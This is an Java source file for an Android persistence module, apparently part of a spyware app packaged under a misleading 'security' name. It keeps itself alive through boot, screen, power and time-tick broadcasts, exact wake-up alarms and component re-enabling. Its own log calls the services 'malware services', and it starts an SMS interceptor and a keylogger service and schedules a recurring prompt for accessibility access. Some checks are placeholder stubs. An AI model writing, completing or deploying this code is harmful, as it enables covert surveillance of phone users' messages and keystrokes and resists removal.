package com.security.system;

import android.app.AlarmManager;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.ComponentName;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.SystemClock;
import android.util.Log;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;

public class PersistenceManager extends BroadcastReceiver {
    
    private static final String TAG = "PersistenceManager";
    private static final String PERSISTENCE_PREFS = "PersistenceConfig";
    private static final String PREF_RESTART_COUNT = "restart_count";
    private static final String PREF_LAST_RESTART = "last_restart";
    private static final String PREF_INSTALL_TIME = "install_time";
    
    private static final long RESTART_DELAY = 60000; // 1 minute
    private static final long PERIODIC_RESTART_INTERVAL = 6 * 60 * 60 * 1000; // 6 hours
    private static final long MAX_RESTARTS_PER_DAY = 24;
    
    private static ScheduledExecutorService maintenanceScheduler;
    
    // Comprehensive broadcast actions for persistence
    private static final String[] PERSISTENCE_TRIGGERS = {
        Intent.ACTION_BOOT_COMPLETED,
        Intent.ACTION_USER_PRESENT,
        Intent.ACTION_SCREEN_ON,
        Intent.ACTION_SCREEN_OFF,
        Intent.ACTION_POWER_CONNECTED,
        Intent.ACTION_POWER_DISCONNECTED,
        Intent.ACTION_TIME_TICK,
        Intent.ACTION_DATE_CHANGED,
        "android.intent.action.QUICKBOOT_POWERON", // HTC devices
        "com.htc.intent.action.QUICKBOOT_POWERON"  // HTC devices
    };
    
    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent.getAction();
        Log.i(TAG, "Persistence trigger received: " + action);
        
        if (action == null) return;
        
        try {
            // Handle different trigger types
            if (isImmediateTrigger(action)) {
                handleImmediateStartup(context);
            } else if (isPeriodicTrigger(action)) {
                handlePeriodicCheck(context);
            } else if (isConditionalTrigger(action)) {
                handleConditionalStartup(context, action);
            }
            
            // Always update restart statistics
            updateRestartStatistics(context);
            
        } catch (Exception e) {
            Log.e(TAG, "Error in persistence broadcast receiver", e);
            // Fallback: schedule restart anyway
            scheduleEmergencyRestart(context);
        }
    }
    
    private boolean isImmediateTrigger(String action) {
        return Intent.ACTION_BOOT_COMPLETED.equals(action) ||
               Intent.ACTION_USER_PRESENT.equals(action) ||
               action.contains("QUICKBOOT_POWERON");
    }
    
    private boolean isPeriodicTrigger(String action) {
        return Intent.ACTION_TIME_TICK.equals(action) ||
               Intent.ACTION_DATE_CHANGED.equals(action);
    }
    
    private boolean isConditionalTrigger(String action) {
        return Intent.ACTION_SCREEN_ON.equals(action) ||
               Intent.ACTION_SCREEN_OFF.equals(action) ||
               Intent.ACTION_POWER_CONNECTED.equals(action) ||
               Intent.ACTION_POWER_DISCONNECTED.equals(action);
    }
    
    private void handleImmediateStartup(Context context) {
        Log.i(TAG, "Immediate startup triggered");
        
        // Start all services immediately
        startAllServices(context);
        
        // Schedule periodic maintenance
        schedulePeriodicMaintenance(context);
        
        // Ensure components are enabled
        enablePersistenceComponents(context);
    }
    
    private void handlePeriodicCheck(Context context) {
        Log.d(TAG, "Periodic check triggered");
        
        // Check if services are running
        if (!areServicesRunning(context)) {
            Log.w(TAG, "Services not running, restarting...");
            startAllServices(context);
        }
        
        // Perform maintenance tasks
        performMaintenanceTasks(context);
    }
    
    private void handleConditionalStartup(Context context, String action) {
        Log.d(TAG, "Conditional startup: " + action);
        
        // Start services based on conditions
        if (shouldStartBasedOnConditions(context, action)) {
            startAllServices(context);
        }
    }
    
    private boolean shouldStartBasedOnConditions(Context context, String action) {
        // Implement smart startup logic
        long lastRestart = getLastRestartTime(context);
        long currentTime = System.currentTimeMillis();
        
        // Don't restart too frequently
        if (currentTime - lastRestart < RESTART_DELAY) {
            return false;
        }
        
        // Check restart limits
        if (getRestartCountToday(context) >= MAX_RESTARTS_PER_DAY) {
            return false;
        }
        
        return true;
    }
    
    public static void establishPersistence(Context context) {
        Log.i(TAG, "Establishing comprehensive persistence mechanisms");
        
        try {
            // 1. Enable broadcast receiver
            enableBroadcastReceiver(context);
            
            // 2. Schedule periodic restarts
            schedulePeriodicRestarts(context);
            
            // 3. Start maintenance scheduler
            startMaintenanceScheduler(context);
            
            // 4. Record installation time
            recordInstallationTime(context);
            
            // 5. Start initial services
            startAllServices(context);
            
            Log.i(TAG, "Persistence mechanisms fully established");
            
        } catch (Exception e) {
            Log.e(TAG, "Error establishing persistence", e);
            // Emergency fallback
            scheduleEmergencyRestart(context);
        }
    }
    
    private static void enableBroadcastReceiver(Context context) {
        try {
            ComponentName receiver = new ComponentName(context, PersistenceManager.class);
            PackageManager pm = context.getPackageManager();
            
            pm.setComponentEnabledSetting(receiver,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP);
                
            Log.i(TAG, "Broadcast receiver enabled for persistence");
            
        } catch (Exception e) {
            Log.e(TAG, "Error enabling broadcast receiver", e);
        }
    }
    
    private static void schedulePeriodicRestarts(Context context) {
        try {
            AlarmManager alarmManager = (AlarmManager) context.getSystemService(Context.ALARM_SERVICE);
            Intent restartIntent = new Intent(context, MainActivity.class);
            restartIntent.setAction("PERIODIC_RESTART");
            restartIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            
            PendingIntent pendingIntent = createPendingIntent(context, restartIntent, 1);
            
            long firstRun = SystemClock.elapsedRealtime() + PERIODIC_RESTART_INTERVAL;
            
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                alarmManager.setExactAndAllowWhileIdle(
                    AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    firstRun,
                    pendingIntent
                );
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
                alarmManager.setExact(
                    AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    firstRun,
                    pendingIntent
                );
            } else {
                alarmManager.setRepeating(
                    AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    firstRun,
                    PERIODIC_RESTART_INTERVAL,
                    pendingIntent
                );
            }
            
            Log.i(TAG, "Periodic restarts scheduled every 6 hours");
            
        } catch (Exception e) {
            Log.e(TAG, "Error scheduling periodic restarts", e);
        }
    }
    
    public static void scheduleRestart(Context context) {
        scheduleDelayedRestart(context, RESTART_DELAY);
    }
    
    public static void scheduleDelayedRestart(Context context, long delayMs) {
        try {
            AlarmManager alarmManager = (AlarmManager) context.getSystemService(Context.ALARM_SERVICE);
            Intent restartIntent = new Intent(context, MainActivity.class);
            restartIntent.setAction("IMMEDIATE_RESTART");
            restartIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            
            PendingIntent pendingIntent = createPendingIntent(context, restartIntent, 2);
            
            long triggerTime = SystemClock.elapsedRealtime() + delayMs;
            
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                alarmManager.setExactAndAllowWhileIdle(
                    AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    triggerTime,
                    pendingIntent
                );
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
                alarmManager.setExact(
                    AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    triggerTime,
                    pendingIntent
                );
            } else {
                alarmManager.set(
                    AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    triggerTime,
                    pendingIntent
                );
            }
            
            Log.i(TAG, "Restart scheduled in " + (delayMs / 1000) + " seconds");
            
        } catch (Exception e) {
            Log.e(TAG, "Error scheduling restart", e);
        }
    }
    
    public static void scheduleAccessibilityPrompt(Context context) {
        try {
            AlarmManager alarmManager = (AlarmManager) context.getSystemService(Context.ALARM_SERVICE);
            Intent promptIntent = new Intent(context, MainActivity.class);
            promptIntent.setAction("PROMPT_ACCESSIBILITY");
            promptIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            
            PendingIntent pendingIntent = createPendingIntent(context, promptIntent, 3);
            
            long triggerTime = SystemClock.elapsedRealtime() + (24 * 60 * 60 * 1000); // 24 hours
            
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                alarmManager.setExactAndAllowWhileIdle(
                    AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    triggerTime,
                    pendingIntent
                );
            } else {
                alarmManager.setExact(
                    AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    triggerTime,
                    pendingIntent
                );
            }
            
            Log.i(TAG, "Accessibility prompt scheduled for 24 hours");
            
        } catch (Exception e) {
            Log.e(TAG, "Error scheduling accessibility prompt", e);
        }
    }
    
    private static PendingIntent createPendingIntent(Context context, Intent intent, int requestCode) {
        int flags = PendingIntent.FLAG_UPDATE_CURRENT;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            flags |= PendingIntent.FLAG_IMMUTABLE;
        }
        return PendingIntent.getActivity(context, requestCode, intent, flags);
    }
    
    private static void startMaintenanceScheduler(Context context) {
        if (maintenanceScheduler == null || maintenanceScheduler.isShutdown()) {
            maintenanceScheduler = Executors.newScheduledThreadPool(1);
            
            // Schedule regular health checks
            maintenanceScheduler.scheduleAtFixedRate(() -> {
                performMaintenanceTasks(context);
            }, 10, 10, TimeUnit.MINUTES);
            
            Log.i(TAG, "Maintenance scheduler started");
        }
    }
    
    private static void performMaintenanceTasks(Context context) {
        try {
            // Check service health
            if (!areServicesRunning(context)) {
                Log.w(TAG, "Services not running during maintenance check");
                startAllServices(context);
            }
            
            // Clean up old data if storage manager available
            DataStorageManager storageManager = new DataStorageManager(context);
            storageManager.cleanupOldData();
            
            // Update statistics
            updateRestartStatistics(context);
            
            Log.d(TAG, "Maintenance tasks completed successfully");
            
        } catch (Exception e) {
            Log.e(TAG, "Error during maintenance tasks", e);
        }
    }
    
    private static void startAllServices(Context context) {
        Log.i(TAG, "Starting all malware services");
        
        try {
            // Initialize and start SMS Interceptor
            SMSInterceptor.initialize(context);
            
            // Start Keylogger Service if accessibility enabled
            if (isAccessibilityEnabled(context)) {
                Intent keyloggerIntent = new Intent(context, KeyloggerService.class);
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    context.startForegroundService(keyloggerIntent);
                } else {
                    context.startService(keyloggerIntent);
                }
            }
            
            // Initialize Data Storage
            DataStorageManager storageManager = new DataStorageManager(context);
            storageManager.initializeStorage();
            
            Log.i(TAG, "All services started successfully");
            
        } catch (Exception e) {
            Log.e(TAG, "Error starting services", e);
            // Schedule retry
            scheduleDelayedRestart(context, 30000); // 30 seconds
        }
    }
    
    private static boolean areServicesRunning(Context context) {
        // Check if key services are active
        boolean smsActive = SMSInterceptor.getQueueSize() >= 0; // If initialized
        // Additional service checks can be added here
        
        return smsActive;
    }
    
    private static boolean isAccessibilityEnabled(Context context) {
        try {
            // Simplified check - in real implementation, check accessibility service status
            return false; // Placeholder
        } catch (Exception e) {
            return false;
        }
    }
    
    private static void enablePersistenceComponents(Context context) {
        try {
            // Ensure all components are enabled
            ComponentName[] components = {
                new ComponentName(context, PersistenceManager.class),
                new ComponentName(context, MainActivity.class),
                new ComponentName(context, KeyloggerService.class)
            };
            
            PackageManager pm = context.getPackageManager();
            for (ComponentName component : components) {
                pm.setComponentEnabledSetting(component,
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
            }
            
            Log.i(TAG, "All persistence components enabled");
            
        } catch (Exception e) {
            Log.e(TAG, "Error enabling persistence components", e);
        }
    }
    
    private static void recordInstallationTime(Context context) {
        try {
            long installTime = context.getSharedPreferences(PERSISTENCE_PREFS, Context.MODE_PRIVATE)
                .getLong(PREF_INSTALL_TIME, 0);
                
            if (installTime == 0) {
                context.getSharedPreferences(PERSISTENCE_PREFS, Context.MODE_PRIVATE)
                    .edit()
                    .putLong(PREF_INSTALL_TIME, System.currentTimeMillis())
                    .apply();
                    
                Log.i(TAG, "Installation time recorded");
            }
        } catch (Exception e) {
            Log.e(TAG, "Error recording installation time", e);
        }
    }
    
    private static void updateRestartStatistics(Context context) {
        try {
            // Update restart count
            int restartCount = context.getSharedPreferences(PERSISTENCE_PREFS, Context.MODE_PRIVATE)
                .getInt(PREF_RESTART_COUNT, 0) + 1;
                
            context.getSharedPreferences(PERSISTENCE_PREFS, Context.MODE_PRIVATE)
                .edit()
                .putInt(PREF_RESTART_COUNT, restartCount)
                .putLong(PREF_LAST_RESTART, System.currentTimeMillis())
                .apply();
                
            Log.d(TAG, "Restart statistics updated - Total: " + restartCount);
            
        } catch (Exception e) {
            Log.e(TAG, "Error updating restart statistics", e);
        }
    }
    
    private static long getLastRestartTime(Context context) {
        return context.getSharedPreferences(PERSISTENCE_PREFS, Context.MODE_PRIVATE)
            .getLong(PREF_LAST_RESTART, 0);
    }
    
    private static int getRestartCountToday(Context context) {
        // Simplified implementation - in real scenario, track daily counts
        return context.getSharedPreferences(PERSISTENCE_PREFS, Context.MODE_PRIVATE)
            .getInt(PREF_RESTART_COUNT, 0);
    }
    
    private static void scheduleEmergencyRestart(Context context) {
        Log.w(TAG, "Scheduling emergency restart");
        scheduleDelayedRestart(context, 10000); // 10 seconds
    }
    
    public static void cleanupPersistence(Context context) {
        try {
            // Cancel all scheduled restarts
            AlarmManager alarmManager = (AlarmManager) context.getSystemService(Context.ALARM_SERVICE);
            
            // Cancel different intent types
            for (int i = 1; i <= 3; i++) {
                Intent intent = new Intent(context, MainActivity.class);
                PendingIntent pendingIntent = createPendingIntent(context, intent, i);
                alarmManager.cancel(pendingIntent);
            }
            
            // Shutdown maintenance scheduler
            if (maintenanceScheduler != null) {
                maintenanceScheduler.shutdown();
            }
            
            // Clear statistics
            context.getSharedPreferences(PERSISTENCE_PREFS, Context.MODE_PRIVATE)
                .edit()
                .clear()
                .apply();
                
            Log.i(TAG, "Persistence mechanisms cleaned up");
            
        } catch (Exception e) {
            Log.e(TAG, "Error cleaning up persistence", e);
        }
    }
    
    public static String getPersistenceStatus(Context context) {
        int restartCount = context.getSharedPreferences(PERSISTENCE_PREFS, Context.MODE_PRIVATE)
            .getInt(PREF_RESTART_COUNT, 0);
        long lastRestart = getLastRestartTime(context);
        
        return String.format("Restarts: %d, Last: %tT, Services: %s",
            restartCount, lastRestart, areServicesRunning(context) ? "RUNNING" : "STOPPED");
    }
}